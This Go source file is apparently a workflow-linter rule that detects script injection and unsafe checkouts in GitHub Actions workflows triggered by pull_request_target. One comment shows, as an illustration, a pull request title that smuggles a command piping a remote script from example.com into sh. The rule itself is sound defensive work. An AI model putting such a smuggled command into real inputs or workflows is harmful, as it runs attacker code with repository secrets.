// Copyright (c) 2026 José M. Requena Plens
// SPDX-License-Identifier: MIT

package main

import (
	"fmt"
	"maps"
	"regexp"
	"slices"
	"sort"
	"strings"
)

// pullRequestTarget is the trigger that runs a workflow from the base branch
// with a token that can write and with the repository's secrets, for a pull
// request from a fork as much as for one from a branch here.
const pullRequestTarget = "pull_request_target"

// eventNameTest matches a condition comparing github.event_name for equality
// with a quoted event name, the one form a workflow here selects an event by.
var eventNameTest = regexp.MustCompile(`github\.event_name\s*==\s*['"]([A-Za-z_]+)['"]`)

// expressionSpace is the white space an expression may carry between its
// tokens.
const expressionSpace = " \t\r\n"

// githubScript is the action whose script: input GitHub substitutes
// expressions into before it runs the result as JavaScript, the one input of a
// step's with: the rule reads beside run:.
const githubScript = "actions/github-script"

// checkTriggers holds a workflow to the events it is triggered by (rule 9).
//
// A job or step condition that compares github.event_name with an event the
// workflow is not triggered by never holds, so the branch it guards is skipped
// and the run still reports success: auto-assign.yml moved to
// pull_request_target while a condition still named pull_request would assign
// no pull request at all, and nothing would turn red.
//
// A workflow triggered by pull_request_target runs with a write token and the
// repository's secrets on a fork's pull request, so it checks out nothing: the
// event payload is all such a job reads. A checkout of the base branch would be
// safe, but no workflow here needs one, and the rule is kept to what can be
// read off the file without resolving a ref.
//
// The same write token is why such a workflow never writes a value its caller
// chooses into a script as an expression: a step's run:, or the script: input
// of actions/github-script. GitHub substitutes the expression into the script
// before the shell or Node reads it, so a pull request titled
// `"; curl -s example.com/x | sh; #` would run as a command; passed through
// env:, the value reaches the script as a variable and is never parsed.
// actionlint flags some of these expressions but not a dispatch input. The
// rule reads each expression as written (see callerReferences), and follows a
// caller value one step further when an env: entry of the workflow, the job or
// the step is set from it and the script reads that entry as ${{ env.NAME }},
// which substitutes the value exactly as the original expression would. A
// step's or a job's outputs and a matrix are refused in a script outright:
// what an output holds is whatever a script wrote at run time, which the file
// does not say, so the rule cannot tell a list of validated numbers from a
// title copied there through env:, and such a value reaches a script through
// env: as safely as any other. No input of any other action is read.
func checkTriggers(pathLabel string, doc map[string]any) []string {
	events := workflowEvents(doc["on"])
	jobs, _ := doc["jobs"].(map[string]any)
	ids := make([]string, 0, len(jobs))
	for id := range jobs {
		ids = append(ids, id)
	}
	sort.Strings(ids)

	var problems []string
	for _, id := range ids {
		job, _ := jobs[id].(map[string]any)
		where := fmt.Sprintf("%s: job %s", pathLabel, id)
		problems = append(problems, untriggeredEvents(where, job["if"], events)...)
		steps, _ := job["steps"].([]any)
		for index, raw := range steps {
			step, _ := raw.(map[string]any)
			stepWhere := fmt.Sprintf("%s step %d", where, index+1)
			problems = append(problems, untriggeredEvents(stepWhere, step["if"], events)...)
			if !events[pullRequestTarget] {
				continue
			}
			uses, _ := step["uses"].(string)
			if isAction(uses, "actions/checkout") {
				problems = append(problems, fmt.Sprintf("%s checks out code in a workflow triggered by %s, which runs "+
					"with a write token and the repository's secrets on a fork's pull request; such a workflow reads "+
					"only the event payload", stepWhere, pullRequestTarget))
			}
			env := callerEnv(doc["env"], job["env"], step["env"])
			run, _ := step["run"].(string)
			problems = append(problems, callerValuesInScript(stepWhere, "run: script", "the shell", run, env)...)
			if isAction(uses, githubScript) {
				with, _ := step["with"].(map[string]any)
				for _, script := range inputValues(with, "script") {
					problems = append(problems, callerValuesInScript(stepWhere, "script: input of "+githubScript,
						"Node", script, env)...)
				}
			}
		}
	}
	return problems
}

// inputValues returns the string values of a step's with: mapping under name
// in any letter case, since the runner hands an action its inputs by name
// without regard to case (Script: reaches actions/github-script as script:).
// Keys are visited in sorted order so the problems come out in a stable one.
func inputValues(with map[string]any, name string) []string {
	keys := make([]string, 0, len(with))
	for key := range with {
		if strings.EqualFold(key, name) {
			keys = append(keys, key)
		}
	}
	sort.Strings(keys)
	values := make([]string, 0, len(keys))
	for _, key := range keys {
		if value, ok := with[key].(string); ok {
			values = append(values, value)
		}
	}
	return values
}

// callerEnv returns, keyed by its name as written, each env: entry a step sees
// whose value reads a caller-chosen value, with what it reads. The scopes are
// the workflow's, the job's and the step's env: mappings in that order, and an
// entry of a narrower scope replaces the one of a wider scope of the same
// name, as GitHub resolves them, so a step that sets a name to a constant
// clears what the job set it to. Names are kept as written, since the
// runner's environment tells TITLE from title, and a value is read against
// the entries of the wider scopes, so TITLE: ${{ env.TITLE }} forwards what
// the job's TITLE carries rather than clearing it.
func callerEnv(scopes ...any) map[string]string {
	env := map[string]string{}
	for _, scope := range scopes {
		entries, _ := scope.(map[string]any)
		inherited := maps.Clone(env)
		for name, raw := range entries {
			value, _ := raw.(string)
			if references := callerReferences(value, inherited); len(references) != 0 {
				env[name] = strings.Join(references, ", ")
			} else {
				delete(env, name)
			}
		}
	}
	return env
}

// taintedEnvEntry is the entry of env an expression's env.property reads,
// matched in any letter case as GitHub matches a property, and what it was
// set from. Of two entries that differ only in case, the first in sorted
// order answers, so the problem reads the same on every run.
func taintedEnvEntry(env map[string]string, property string) (name, from string, tainted bool) {
	for _, candidate := range slices.Sorted(maps.Keys(env)) {
		if strings.EqualFold(candidate, property) {
			return candidate, env[candidate], true
		}
	}
	return "", "", false
}

// callerValuesInScript reports each value a caller chooses that script takes
// as an expression; sink names where the script is written, reader what runs
// it, and env the entries callerEnv found set from a caller value.
func callerValuesInScript(where, sink, reader, script string, env map[string]string) []string {
	var problems []string
	for _, reference := range callerReferences(script, env) {
		problems = append(problems, fmt.Sprintf("%s writes an expression reading %s into its %s in a workflow "+
			"triggered by %s, where the caller can choose the value and %s would parse it as code; pass it "+
			"through env: and read the variable", where, reference, sink, pullRequestTarget, reader))
	}
	return problems
}

// callerReferences returns, for each ${{ }} expression of script in order, the
// values it reads that the caller of a run chooses, each named once per
// expression: inputs (a dispatch input), github.event (the event payload, a
// pull request's title, body and branch among it), github.head_ref (the head
// branch's name), and github when the expression reads the whole context, as
// toJSON(github) does, or indexes it by anything but a string literal.
//
// An expression is read up to the }} that closes it outside a string literal,
// so a brace in a format() string neither ends it nor hides what follows; a
// property is read in the dot form and the index form alike (github['event']),
// in any letter case, since GitHub matches context and property names so.
// github.event_name, github.event_path and every other property of github are
// none of them. steps, needs and matrix are named whenever an expression
// reads them: a step's or a job's outputs and a matrix's values are what a
// script or a configuration wrote, which the file cannot vouch for. env, the
// entries callerEnv found set from a caller value, adds env.NAME for an
// expression that reads one of them, and env for one that reads the whole
// context or indexes it by anything but a string literal while any of them is
// set.
func callerReferences(script string, env map[string]string) []string {
	var references []string
	for {
		start := strings.Index(script, "${{")
		if start < 0 {
			return references
		}
		var body string
		body, script = expressionBody(script[start+len("${{"):])
		references = append(references, expressionCallerReferences(body, env)...)
	}
}

// expressionBody splits text, which follows the ${{ of an expression, at the
// }} that closes it outside a string literal, returning the expression and
// what follows it. An expression never closed runs to the end of text.
func expressionBody(text string) (body, rest string) {
	for i := 0; i < len(text); {
		switch {
		case text[i] == '\'' || text[i] == '"':
			i = skipLiteral(text, i)
		case strings.HasPrefix(text[i:], "}}"):
			return text[:i], text[i+len("}}"):]
		default:
			i++
		}
	}
	return text, ""
}

// skipLiteral returns the index just past the string literal that opens at
// text[start], or len(text) when it is never closed. GitHub escapes a quote
// inside a literal by doubling it, which reads here as one literal closing and
// the next opening, with the same end.
func skipLiteral(text string, start int) int {
	end := strings.IndexByte(text[start+1:], text[start])
	if end < 0 {
		return len(text)
	}
	return start + 1 + end + 1
}

// expressionCallerReferences returns the caller-chosen values one expression
// body reads, as callerReferences names them. An identifier that follows a
// dot is a property rather than a context, and is not read as one.
func expressionCallerReferences(body string, env map[string]string) []string {
	var references []string
	seen := map[string]bool{}
	var previous byte
	for i := 0; i < len(body); {
		c := body[i]
		switch {
		case c == '\'' || c == '"':
			i = skipLiteral(body, i)
			previous = c
		case isIdentifierByte(c):
			end := identifierEnd(body, i)
			if previous != '.' {
				reference := callerRoot(strings.ToLower(body[i:end]), body[end:], env)
				if reference != "" && !seen[reference] {
					seen[reference] = true
					references = append(references, reference)
				}
			}
			previous = body[end-1]
			i = end
		case strings.IndexByte(expressionSpace, c) >= 0:
			i++
		default:
			previous = c
			i++
		}
	}
	return references
}

// callerRoot names the caller-chosen value a context identifier reads, given
// the text that follows it and the env: entries set from a caller value, or
// returns "" when it reads none.
func callerRoot(context, after string, env map[string]string) string {
	switch context {
	case "inputs", "steps", "needs", "matrix":
		return context
	case "env":
		if len(env) == 0 {
			return ""
		}
		property, named := firstProperty(after)
		if !named {
			return "env"
		}
		if name, from, tainted := taintedEnvEntry(env, property); tainted {
			return "env." + name + ", which env: sets from " + from + ","
		}
	case "github":
		property, named := firstProperty(after)
		switch {
		case !named:
			return "github"
		case property == "event":
			return "github.event"
		case property == "head_ref":
			return "github.head_ref"
		}
	}
	return ""
}

// firstProperty reads, lowered, the property a context is accessed by at the
// start of after, in the dot form or the index form with a string literal. It
// reports false when after accesses no property, so the expression reads the
// whole context, or indexes it by anything but a string literal, so which
// property it reads is not written in the expression.
func firstProperty(after string) (string, bool) {
	after = strings.TrimLeft(after, expressionSpace)
	switch {
	case strings.HasPrefix(after, "."):
		after = strings.TrimLeft(after[1:], expressionSpace)
		end := identifierEnd(after, 0)
		return strings.ToLower(after[:end]), end > 0
	case strings.HasPrefix(after, "["):
		after = strings.TrimLeft(after[1:], expressionSpace)
		if after == "" || (after[0] != '\'' && after[0] != '"') {
			return "", false
		}
		closing := strings.IndexByte(after[1:], after[0])
		if closing < 0 || !strings.HasPrefix(strings.TrimLeft(after[closing+2:], expressionSpace), "]") {
			return "", false
		}
		return strings.ToLower(after[1 : closing+1]), true
	}
	return "", false
}

// identifierEnd returns the index just past the run of identifier bytes that
// starts at text[start].
func identifierEnd(text string, start int) int {
	end := start
	for end < len(text) && isIdentifierByte(text[end]) {
		end++
	}
	return end
}

// isIdentifierByte reports whether c can be part of a context or property
// name, which GitHub spells with letters, digits, underscores and hyphens.
func isIdentifierByte(c byte) bool {
	return c == '_' || c == '-' || ('a' <= c && c <= 'z') || ('A' <= c && c <= 'Z') || ('0' <= c && c <= '9')
}

// workflowEvents returns the events an on: key names, in any of the three
// spellings GitHub accepts: one event, a list of them, or a mapping keyed by
// them.
func workflowEvents(on any) map[string]bool {
	events := map[string]bool{}
	switch value := on.(type) {
	case string:
		events[value] = true
	case []any:
		for _, item := range value {
			if name, ok := item.(string); ok {
				events[name] = true
			}
		}
	case map[string]any:
		for name := range value {
			events[name] = true
		}
	}
	return events
}

// untriggeredEvents reports each event a condition compares github.event_name
// with that the workflow is not triggered by.
func untriggeredEvents(where string, condition any, events map[string]bool) []string {
	text, _ := condition.(string)
	var problems []string
	for _, match := range eventNameTest.FindAllStringSubmatch(text, -1) {
		if events[match[1]] {
			continue
		}
		problems = append(problems, fmt.Sprintf("%s tests github.event_name == '%s', an event the workflow is not "+
			"triggered by, so that branch of the condition never holds and the run still succeeds", where, match[1]))
	}
	return problems
}

// isAction reports whether a step's uses: is the action named by action at any
// reference.
func isAction(uses, action string) bool {
	name, _, _ := strings.Cut(strings.TrimSpace(uses), "@")
	return strings.EqualFold(name, action)
}
